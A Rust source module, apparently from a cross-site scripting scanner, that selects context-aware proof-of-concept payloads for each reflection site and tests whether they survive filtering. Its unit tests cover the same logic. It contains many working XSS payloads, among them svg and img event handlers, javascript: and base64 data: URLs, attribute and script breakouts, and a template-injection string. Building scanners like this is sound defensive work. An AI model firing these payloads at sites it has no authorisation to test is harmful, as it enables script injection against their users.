//! Context-aware PoC payloads.
//!
//! A reflection site is only exploitable in ways its context allows: `<` opens a
//! tag in HTML text but is inert inside a quoted attribute, where `"` is what
//! matters; inside a JavaScript string neither helps without the closing quote.
//! For each site the candidates below are filtered by what is known to reach
//! the page — raw, or HTML-encoded where the browser decodes it anyway — then
//! the best one is sent once to confirm that it survives.

use crate::classify::Confidence;
use crate::context::{Context, ContextKind, Role};

/// One payload to try at a reflection site.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Candidate {
    pub payload: String,
    /// Probed characters the payload depends on.
    pub requires: Vec<char>,
    /// The payload is meant to stay inside the value it lands in (a handler's
    /// code, a URL, a `srcdoc` document). Its barrier character — the one that
    /// would end the value if it arrived raw — is then only usable HTML-encoded,
    /// and every other character is as good HTML-encoded as raw.
    pub inside: bool,
}

/// Ends any raw-text element and opens an event handler; works from script,
/// style and JSON-in-script contexts alike.
pub const CLOSE_SCRIPT: &str = "</script><svg onload=alert(1)>";
pub const CLOSE_STYLE: &str = "</style><svg onload=alert(1)>";

/// Markup that runs as soon as it is parsed.
const MARKUP: &str = "<svg onload=alert(1)>";

const BREAKOUT: &[char] = &['<', '>', '/', '=', ' '];
const TAG: &[char] = &['<', '>', '=', ' '];
const TAG_SLASH: &[char] = &['<', '>', '=', '/'];
const SCRIPT: &[char] = &['<', '>', '(', ')', '/'];
const EVENT_ATTR: &[char] = &['"', '=', ' ', '(', ')'];
const JS_CALL_DQ: &[char] = &['"', '(', ')'];
const JS_STATEMENT_DQ: &[char] = &['"', ';', '(', ')', '/'];
const JS_CALL_SQ: &[char] = &['\'', '(', ')'];
const JS_STATEMENT_SQ: &[char] = &['\'', ';', '(', ')', '/'];

fn c(payload: impl Into<String>, requires: &'static [char]) -> Candidate {
    Candidate { payload: payload.into(), requires: requires.to_vec(), inside: false }
}

/// A payload that keeps the value intact: an event handler's script, a URL.
fn inside(payload: impl Into<String>, requires: &'static [char]) -> Candidate {
    Candidate { inside: true, ..c(payload, requires) }
}

/// `prefix`, then whatever elements have to be closed at this site, then markup.
fn after_close(ctx: &Context, prefix: impl Into<String>, requires: &'static [char]) -> Candidate {
    let mut payload = prefix.into();
    let mut needs = requires.to_vec();
    if !ctx.close.is_empty() {
        payload.push_str(&ctx.close.concat());
        for ch in BREAKOUT {
            if !needs.contains(ch) {
                needs.push(*ch);
            }
        }
    }
    payload.push_str(MARKUP);
    Candidate { payload, requires: needs, inside: false }
}

/// Event handlers that fire without the user having to click what holds them.
const SELF_FIRING: &[&str] = &[
    "onload", "onerror", "onfocus", "onblur", "onfocusin", "onfocusout", "onmouseover", "onmouseenter", "onmousedown", "onpointerover", "onpointerenter",
    "onpointerdown", "onanimationstart", "onanimationend", "ontoggle", "onpageshow", "onpagehide", "onscrollend", "onplay", "onstart", "onbegin", "onfinish",
    "onunhandledrejection",
];

/// Elements that load their URL by themselves; the others need a click or a submit.
const SELF_LOADING: &[&str] = &["iframe", "frame", "embed", "object", "portal"];

/// Payloads for a reflection inside the JavaScript of an event handler.
fn handler_candidates(script: Option<ContextKind>) -> Vec<Candidate> {
    match script {
        Some(ContextKind::JsStringSq) => vec![inside("'-alert(1)-'", JS_CALL_SQ), inside("';alert(1)//", JS_STATEMENT_SQ)],
        Some(ContextKind::JsStringDq) => vec![inside("\"-alert(1)-\"", JS_CALL_DQ), inside("\";alert(1)//", JS_STATEMENT_DQ)],
        Some(ContextKind::JsTemplate) => vec![inside("${alert(1)}", &['{', '}', '(', ')'])],
        Some(ContextKind::JsComment) => vec![inside("*/alert(1)/*", &['/', '(', ')'])],
        _ => vec![inside("alert(1)//", &['(', ')', '/']), inside("alert(1);", &['(', ')', ';']), inside(";alert(1)//", &[';', '(', ')', '/'])],
    }
}

/// Payloads worth trying at a reflection site, most promising first.
pub fn candidates(ctx: &Context) -> Vec<Candidate> {
    let tag = ctx.tag.as_deref().unwrap_or("");
    // Markup does nothing until these elements are closed.
    let confined = !ctx.close.is_empty();
    match ctx.kind {
        ContextKind::HtmlText | ContextKind::XmlText => {
            if confined || ctx.role == Some(Role::Template) {
                return vec![after_close(ctx, "", &[])];
            }
            let mut out = Vec::new();
            if ctx.role == Some(Role::Mustache) {
                out.push(c("{{constructor.constructor('alert(1)')()}}", &['{', '}', '(', ')', '\'']));
                out.push(c("{{7*7}}", &['{', '}', '*']));
            }
            if ctx.kind == ContextKind::XmlText {
                // XHTML and SVG are parsed as XML: markup must be well-formed and namespaced.
                out.push(c("<script xmlns=\"http://www.w3.org/1999/xhtml\">alert(1)</script>", &['<', '>', '"', '/', '=', ' ', '(', ')']));
                out.push(c("<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>", &['<', '>', '"', '/', '=', ' ', '(', ')']));
            }
            out.push(c(MARKUP, TAG));
            out.push(c("<svg/onload=alert(1)>", TAG_SLASH));
            out.push(c("<img src=x onerror=alert(1)>", &['<', '>', '=', ' ', '(', ')']));
            if ctx.kind == ContextKind::HtmlText {
                out.push(c("<script>alert(1)</script>", SCRIPT));
            }
            out
        }
        ContextKind::HtmlComment => vec![after_close(ctx, "-->", BREAKOUT), after_close(ctx, "<!-->", TAG)],
        // `<plaintext>` is never closed: the rest of the page is text for good.
        ContextKind::RcData if tag == "plaintext" => Vec::new(),
        ContextKind::RcData => vec![after_close(ctx, format!("</{tag}>"), BREAKOUT)],
        // A tag opened inside a template or a select is dropped, attributes and all.
        ContextKind::TagName | ContextKind::AttrName if confined => Vec::new(),
        ContextKind::TagName => vec![c("svg onload=alert(1)>", &[' ', '=', '(', ')', '>']), c("script>alert(1)</script>", &['>', '(', ')', '/', '<'])],
        ContextKind::AttrName => vec![c("autofocus onfocus=alert(1) x=", &[' ', '=', '(', ')']), c("onmouseover=alert(1) x=", &[' ', '=', '(', ')'])],
        ContextKind::AttrDouble | ContextKind::AttrSingle | ContextKind::AttrUnquoted => {
            let mut out = Vec::new();
            // What the value is used for decides whether it has to be left at all.
            match ctx.role {
                Some(Role::EventHandler) => out.extend(handler_candidates(ctx.script)),
                Some(Role::Url) if ctx.at_value_start => {
                    out.push(inside("javascript:alert(1)//", &[':', '(', ')', '/']));
                    // Frames take a document of its own too, where a `javascript:` is filtered.
                    if SELF_LOADING.contains(&tag) {
                        out.push(inside("data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", &[':', ',', ';', '=']));
                    }
                }
                Some(Role::Srcdoc) => out.push(inside("<script>alert(1)</script>", SCRIPT)),
                _ => {}
            }
            let quote = match ctx.kind {
                ContextKind::AttrDouble => "\"",
                ContextKind::AttrSingle => "'",
                _ => "",
            };
            if confined {
                // Only closing the element gets markup to run; an attribute added
                // to it (an `onfocus` on a `<script>`, say) would not.
                out.push(after_close(ctx, format!("{quote}>"), BREAKOUT));
                return out;
            }
            match ctx.kind {
                ContextKind::AttrDouble => {
                    out.push(c("\"><svg onload=alert(1)>", &['"', '<', '>', '=', ' ']));
                    out.push(c("\" autofocus onfocus=alert(1) x=\"", EVENT_ATTR));
                    out.push(c("\"-alert(1)-\"", JS_CALL_DQ));
                    out.push(c("\";alert(1)//", JS_STATEMENT_DQ));
                }
                ContextKind::AttrSingle => {
                    out.push(c("'><svg onload=alert(1)>", &['\'', '<', '>', '=', ' ']));
                    out.push(c("' autofocus onfocus=alert(1) x='", &['\'', '=', ' ', '(', ')']));
                    out.push(c("'-alert(1)-'", JS_CALL_SQ));
                    out.push(c("';alert(1)//", JS_STATEMENT_SQ));
                }
                _ => {
                    out.push(c(" autofocus onfocus=alert(1) x=\"", &[' ', '=', '(', ')']));
                    out.push(c(" onmouseover=alert(1) x=\"", &[' ', '=', '(', ')']));
                    out.push(c("><svg onload=alert(1)>", &['>', '<', '=', ' ']));
                }
            }
            out
        }
        ContextKind::JsStringDq => vec![c("\"-alert(1)-\"", JS_CALL_DQ), c("\";alert(1)//", JS_STATEMENT_DQ), c(CLOSE_SCRIPT, BREAKOUT)],
        ContextKind::JsStringSq => vec![c("'-alert(1)-'", JS_CALL_SQ), c("';alert(1)//", JS_STATEMENT_SQ), c(CLOSE_SCRIPT, BREAKOUT)],
        ContextKind::JsTemplate => vec![c("${alert(1)}", &['{', '}', '(', ')']), c(CLOSE_SCRIPT, BREAKOUT)],
        ContextKind::JsCode => vec![c("alert(1)//", &['(', ')', '/']), c("alert(1);", &['(', ')', ';']), c(CLOSE_SCRIPT, BREAKOUT)],
        ContextKind::JsComment => vec![c("\nalert(1)", &['\n', '(', ')']), c("*/alert(1)/*", &['/', '(', ')']), c(CLOSE_SCRIPT, BREAKOUT)],
        ContextKind::CssCode | ContextKind::CssString | ContextKind::CssComment => vec![c(CLOSE_STYLE, BREAKOUT)],
        ContextKind::JsonString | ContextKind::JsonCode => {
            if tag == "script" { vec![c(CLOSE_SCRIPT, BREAKOUT)] } else { Vec::new() }
        }
        ContextKind::Text => Vec::new(),
    }
}

/// Whether every character a payload depends on reaches the page in a usable
/// form. `raw` and `encoded` tell, for one character, whether the application
/// reflects it verbatim or HTML-encoded.
pub fn feasible(cand: &Candidate, ctx: &Context, raw: &impl Fn(char) -> bool, encoded: &impl Fn(char) -> bool) -> bool {
    let decodes = ctx.decodes_entities();
    cand.requires.iter().all(|&ch| {
        let (raw, encoded) = (raw(ch), encoded(ch));
        if !cand.inside {
            return raw;
        }
        match ctx.barrier() == Some(ch) {
            // Raw, it would end the very value the payload is meant to stay in.
            true => encoded && decodes,
            // Where the browser decodes entities, an encoded character is as good.
            false => raw || (encoded && decodes),
        }
    })
}

/// The least confidence a site deserves once one of its payloads goes through.
/// v5's character sets describe breaking out of an attribute with `<`, `>` and
/// a quote; a handler's script or a `javascript:` URL needs none of those.
pub fn floor(ctx: &Context) -> Option<Confidence> {
    let tag = ctx.tag.as_deref().unwrap_or("");
    let attr = ctx.attr.as_deref().unwrap_or("");
    match ctx.role {
        Some(Role::EventHandler) => Some(if SELF_FIRING.contains(&attr) { Confidence::High } else { Confidence::Medium }),
        Some(Role::Url) if ctx.at_value_start => Some(if SELF_LOADING.contains(&tag) { Confidence::High } else { Confidence::Medium }),
        Some(Role::Srcdoc) => Some(Confidence::High),
        _ => None,
    }
}

/// ASCII case-insensitive search, for applications that change the case of input.
pub fn contains_ignore_ascii_case(haystack: &str, needle: &str) -> bool {
    if needle.is_empty() {
        return true;
    }
    let (h, n) = (haystack.as_bytes(), needle.as_bytes());
    h.windows(n.len()).any(|w| w.eq_ignore_ascii_case(n))
}

/// Whether a payload came back usable: verbatim, or — where the browser decodes
/// entities before using the value — in HTML-encoded form.
pub fn reflected(body: &str, payload: &str, decodes_entities: bool) -> bool {
    if contains_ignore_ascii_case(body, payload) {
        return true;
    }
    decodes_entities && contains_ignore_ascii_case(&crate::context::decode_entities(body), payload)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::context::ContextKind::*;

    fn ctx(kind: ContextKind, tag: Option<&str>, attr: Option<&str>) -> Context {
        Context::with(kind, tag.map(str::to_string), attr.map(str::to_string))
    }

    fn payloads(ctx: &Context) -> Vec<String> {
        candidates(ctx).into_iter().map(|c| c.payload).collect()
    }

    #[test]
    fn every_markup_context_has_candidates() {
        for kind in [HtmlText, XmlText, HtmlComment, RcData, TagName, AttrName, AttrDouble, AttrSingle, AttrUnquoted] {
            assert!(!candidates(&ctx(kind, Some("div"), Some("value"))).is_empty(), "{kind:?}");
        }
        for kind in [JsCode, JsStringSq, JsStringDq, JsTemplate, JsComment, CssCode, CssString, CssComment] {
            assert!(!candidates(&ctx(kind, Some("script"), None)).is_empty(), "{kind:?}");
        }
        assert!(!candidates(&ctx(JsonString, Some("script"), None)).is_empty());
        assert!(candidates(&ctx(JsonString, None, None)).is_empty(), "standalone JSON is not rendered as HTML");
        assert!(candidates(&ctx(Text, None, None)).is_empty());
        assert!(candidates(&ctx(RcData, Some("plaintext"), None)).is_empty());
    }

    #[test]
    fn requirements_only_reference_probed_characters() {
        // The scanner probes every character its sites' candidates depend on,
        // on top of the standard list.
        let probed: Vec<char> = [crate::probe::CLASSIC_CHARS, crate::probe::EXTRA_CHARS, &[':', '*', ',', ';']].concat();
        let mut sites = vec![
            ctx(HtmlText, Some("title"), Some("x")),
            ctx(XmlText, None, None),
            ctx(HtmlComment, None, None),
            ctx(RcData, Some("title"), None),
            ctx(TagName, None, None),
            ctx(AttrName, None, None),
            ctx(AttrDouble, Some("input"), Some("value")),
            ctx(AttrSingle, None, None),
            ctx(AttrUnquoted, None, None),
            ctx(JsCode, Some("script"), None),
            ctx(JsStringSq, Some("script"), None),
            ctx(JsStringDq, Some("script"), None),
            ctx(JsTemplate, Some("script"), None),
            ctx(JsComment, Some("script"), None),
            ctx(CssCode, Some("style"), None),
            ctx(CssString, Some("style"), None),
            ctx(CssComment, Some("style"), None),
            ctx(JsonString, Some("script"), None),
        ];
        // The same positions inside elements that have to be closed first.
        let plain: Vec<Context> = sites.iter().take(9).cloned().collect();
        sites.extend(plain.into_iter().map(|c| Context { close: vec!["</template>"], ..c }));
        sites.push(Context { role: Some(Role::EventHandler), script: Some(JsStringSq), ..ctx(AttrDouble, Some("div"), Some("onclick")) });
        sites.push(Context { role: Some(Role::Url), at_value_start: true, ..ctx(AttrDouble, Some("a"), Some("href")) });
        sites.push(Context { role: Some(Role::Srcdoc), ..ctx(AttrDouble, Some("iframe"), Some("srcdoc")) });
        sites.push(Context { role: Some(Role::Mustache), ..ctx(HtmlText, None, None) });
        for site in &sites {
            for cand in candidates(site) {
                for ch in &cand.requires {
                    assert!(probed.contains(ch), "{site:?}: {ch:?} in {}", cand.payload);
                }
            }
        }
    }

    #[test]
    fn candidates_match_their_context() {
        assert_eq!(payloads(&ctx(RcData, Some("textarea"), None)), ["</textarea><svg onload=alert(1)>"]);
        assert_eq!(payloads(&ctx(HtmlComment, None, None)), ["--><svg onload=alert(1)>", "<!--><svg onload=alert(1)>"]);
        assert_eq!(payloads(&ctx(AttrDouble, Some("input"), Some("value")))[0], "\"><svg onload=alert(1)>");
        assert_eq!(payloads(&ctx(JsTemplate, Some("script"), None))[0], "${alert(1)}");
        assert_eq!(payloads(&ctx(CssString, Some("style"), None)), [CLOSE_STYLE]);
        assert_eq!(payloads(&ctx(AttrUnquoted, None, None))[2], "><svg onload=alert(1)>");
        assert_eq!(payloads(&ctx(XmlText, None, None)).len(), 5);
        assert_eq!(payloads(&ctx(HtmlText, None, None)).len(), 4);
    }

    #[test]
    fn inert_elements_are_closed_before_markup() {
        let confined = |kind: ContextKind, tag: Option<&str>, close: &'static str| Context { close: vec![close], ..ctx(kind, tag, None) };
        assert_eq!(payloads(&confined(HtmlText, Some("option"), "</select>")), ["</select><svg onload=alert(1)>"]);
        assert_eq!(payloads(&confined(AttrDouble, Some("option"), "</select>")), ["\"></select><svg onload=alert(1)>"]);
        assert_eq!(payloads(&confined(AttrUnquoted, Some("option"), "</select>")), ["></select><svg onload=alert(1)>"]);
        assert_eq!(payloads(&confined(HtmlComment, None, "</template>")), ["--></template><svg onload=alert(1)>", "<!--></template><svg onload=alert(1)>"]);
        // A script tag's attribute: the element's own content has to be closed.
        assert_eq!(payloads(&confined(AttrDouble, Some("script"), "</script>")), ["\"></script><svg onload=alert(1)>"]);
        assert_eq!(payloads(&confined(AttrDouble, Some("style"), "</style>")), ["\"></style><svg onload=alert(1)>"]);
        // Inside a template or a select, a new tag and its attributes are dropped.
        assert!(payloads(&confined(TagName, None, "</template>")).is_empty());
        assert!(payloads(&confined(AttrName, None, "</select>")).is_empty());
        // Their own handlers still fire.
        let handler = Context { role: Some(Role::EventHandler), script: Some(JsStringSq), ..confined(AttrDouble, Some("option"), "</select>") };
        assert_eq!(payloads(&handler), ["'-alert(1)-'", "';alert(1)//", "\"></select><svg onload=alert(1)>"]);
    }

    #[test]
    fn role_candidates_stay_inside_the_value() {
        let handler = |script, attr: &'static str| Context { role: Some(Role::EventHandler), script: Some(script), ..ctx(AttrDouble, Some("div"), Some(attr)) };
        assert_eq!(
            payloads(&handler(JsStringSq, "onclick")),
            ["'-alert(1)-'", "';alert(1)//", "\"><svg onload=alert(1)>", "\" autofocus onfocus=alert(1) x=\"", "\"-alert(1)-\"", "\";alert(1)//"]
        );
        assert_eq!(payloads(&handler(JsCode, "onclick"))[0], "alert(1)//");
        assert_eq!(payloads(&handler(JsTemplate, "onclick"))[0], "${alert(1)}");
        assert!(candidates(&handler(JsStringSq, "onclick"))[..2].iter().all(|c| c.inside));
        assert!(!candidates(&handler(JsStringSq, "onclick"))[2..].iter().any(|c| c.inside));

        let url = Context { role: Some(Role::Url), at_value_start: true, ..ctx(AttrDouble, Some("iframe"), Some("src")) };
        assert_eq!(payloads(&url)[0], "javascript:alert(1)//");
        let url_mid = Context { role: Some(Role::Url), at_value_start: false, ..ctx(AttrDouble, Some("a"), Some("href")) };
        assert!(!payloads(&url_mid).iter().any(|p| p.starts_with("javascript:")));

        let srcdoc = Context { role: Some(Role::Srcdoc), ..ctx(AttrDouble, Some("iframe"), Some("srcdoc")) };
        assert_eq!(payloads(&srcdoc)[0], "<script>alert(1)</script>");
        let mustache = Context { role: Some(Role::Mustache), ..ctx(HtmlText, Some("div"), None) };
        assert_eq!(payloads(&mustache)[0], "{{constructor.constructor('alert(1)')()}}");
        // A meta refresh cannot run `javascript:` in a current browser.
        let refresh = Context { role: Some(Role::MetaRefresh), at_value_start: true, ..ctx(AttrDouble, Some("meta"), Some("content")) };
        assert!(!payloads(&refresh).iter().any(|p| p.starts_with("javascript:")));
    }

    #[test]
    fn feasibility() {
        let all = |_c: char| true;
        let none = |_c: char| false;
        let breakout = c("<svg onload=alert(1)>", TAG);
        assert!(feasible(&breakout, &ctx(HtmlText, None, None), &all, &none));
        assert!(!feasible(&breakout, &ctx(HtmlText, None, None), &none, &all), "HTML-encoded markup is text");
        // Only `<` and `>` survive: no candidate of HTML text applies.
        let only_angles = |c: char| c == '<' || c == '>';
        assert!(candidates(&ctx(HtmlText, None, None)).iter().all(|c| !feasible(c, &ctx(HtmlText, None, None), &only_angles, &none)));

        // An event handler runs its value as code after decoding entities: the
        // single quote works there although the application encodes it.
        let handler = Context { role: Some(Role::EventHandler), script: Some(JsStringSq), ..ctx(AttrDouble, Some("div"), Some("onclick")) };
        let list = candidates(&handler);
        assert!(feasible(&list[0], &handler, &|c| c != '\'', &|c| c == '\''), "{}", list[0].payload);
        assert!(!feasible(&list[0], &handler, &|c| c != '\'', &none), "not when the quote is dropped");
        // The attribute's own quote, raw, would end the value the payload stays in.
        let dq_handler = Context { role: Some(Role::EventHandler), script: Some(JsStringDq), ..ctx(AttrDouble, Some("div"), Some("onclick")) };
        let candidate = candidates(&dq_handler).remove(0);
        assert!(!feasible(&candidate, &dq_handler, &|c| c != '<', &|c| c == '<'));
        assert!(feasible(&candidate, &dq_handler, &|c| matches!(c, '(' | ')'), &|c| c == '"'));
        // The same encoded quote is harmless in an ordinary attribute.
        let plain = ctx(AttrDouble, Some("input"), Some("value"));
        assert!(!candidates(&plain).iter().any(|cand| feasible(cand, &plain, &|c| matches!(c, '(' | ')'), &|c| c == '"')));

        // `javascript:` needs its colon, raw or (decoded) encoded.
        let url = Context { role: Some(Role::Url), at_value_start: true, ..ctx(AttrDouble, Some("a"), Some("href")) };
        assert!(!feasible(&candidates(&url)[0], &url, &|c| c != ':', &none));
        assert!(feasible(&candidates(&url)[0], &url, &|c| c != ':', &|c| c == ':'));
    }

    #[test]
    fn confidence_floors() {
        let handler = |attr: &'static str| Context { role: Some(Role::EventHandler), ..ctx(AttrDouble, Some("div"), Some(attr)) };
        assert_eq!(floor(&handler("onclick")), Some(Confidence::Medium));
        assert_eq!(floor(&handler("onmouseover")), Some(Confidence::High));
        assert_eq!(floor(&ctx(HtmlText, None, None)), None);
        let url = |tag: &'static str, at_start: bool| Context { role: Some(Role::Url), at_value_start: at_start, ..ctx(AttrDouble, Some(tag), Some("href")) };
        assert_eq!(floor(&url("a", true)), Some(Confidence::Medium));
        assert_eq!(floor(&url("a", false)), None);
        assert_eq!(floor(&url("iframe", true)), Some(Confidence::High));
        assert_eq!(floor(&Context { role: Some(Role::Srcdoc), ..ctx(AttrDouble, None, None) }), Some(Confidence::High));
    }

    #[test]
    fn case_insensitive_search() {
        assert!(contains_ignore_ascii_case("<SVG ONLOAD=ALERT(1)>", "<svg onload=alert(1)>"));
        assert!(!contains_ignore_ascii_case("<svg onload=alert(2)>", "<svg onload=alert(1)>"));
        assert!(contains_ignore_ascii_case("", ""));
        assert!(!contains_ignore_ascii_case("abc", "abcd"));
    }

    #[test]
    fn reflection_tolerates_entity_encoding_where_the_browser_decodes_it() {
        let body = r#"<div onclick="go(&#39;-alert(1)-&#39;)">"#;
        assert!(!reflected(body, "'-alert(1)-'", false));
        assert!(reflected(body, "'-alert(1)-'", true));
        assert!(reflected("<svg onload=alert(1)>", "<svg onload=alert(1)>", false));
        assert!(!reflected("&lt;svg onload=alert(1)&gt;", "<svg onload=alert(1)>", false));
        // Mixed case in the response still counts.
        assert!(reflected("<div onclick=\"go(&#39;-ALERT(1)-&#39;)\">", "'-alert(1)-'", true));
    }
}
